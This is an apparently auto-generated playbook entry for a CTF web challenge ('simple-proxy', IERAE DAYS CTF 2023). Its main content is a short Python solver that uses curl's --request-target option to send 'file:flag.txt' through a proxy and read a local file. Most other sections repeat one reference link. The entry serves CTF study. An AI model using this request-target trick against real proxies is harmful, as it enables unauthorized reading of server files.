# solver

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-96C73F0822F52252`
> Repository: jesusgavancho/my-ctf-challenges
> Original path: challenges/202312_IERAE_DAYS_CTF_2023/web/simple-proxy/solver/exploit.py
> Source: https://github.com/jesusgavancho/my-ctf-challenges/blob/325bbde6aaf1b2b2d07f3ddedf734094af81ec94/challenges/202312_IERAE_DAYS_CTF_2023/web/simple-proxy/solver/exploit.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** My CTF Challenges
**Difficulty:** 

## Description

ref. https://github.com/hyperium/http/blob/v1.1.0/src/uri/mod.rs#L847-L863

## Concept

ref. https://github.com/hyperium/http/blob/v1.1.0/src/uri/mod.rs#L847-L863

## Objective

Use the documented solver script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solver
- web_exploitation

## Tools

curl, file

## Phases

### analysis: Review the documented script

ref. https://github.com/hyperium/http/blob/v1.1.0/src/uri/mod.rs#L847-L863

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solver

Run the documented solver script with challenge-specific values.

```python
import subprocess
import os

APP_HOST = os.environ["APP_HOST"]

# ref. https://github.com/hyperium/http/blob/v1.1.0/src/uri/mod.rs#L847-L863
proc = subprocess.run(
    ["curl", f"http://{APP_HOST}", "--request-target", "file:flag.txt"],
    text=True,
    capture_output=True,
)
assert proc.returncode == 0
print(proc.stdout)
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `jesusgavancho/my-ctf-challenges`
- Path: `challenges/202312_IERAE_DAYS_CTF_2023/web/simple-proxy/solver/exploit.py`
- Commit: `325bbde6aaf1b2b2d07f3ddedf734094af81ec94`
- URL: https://github.com/jesusgavancho/my-ctf-challenges/blob/325bbde6aaf1b2b2d07f3ddedf734094af81ec94/challenges/202312_IERAE_DAYS_CTF_2023/web/simple-proxy/solver/exploit.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
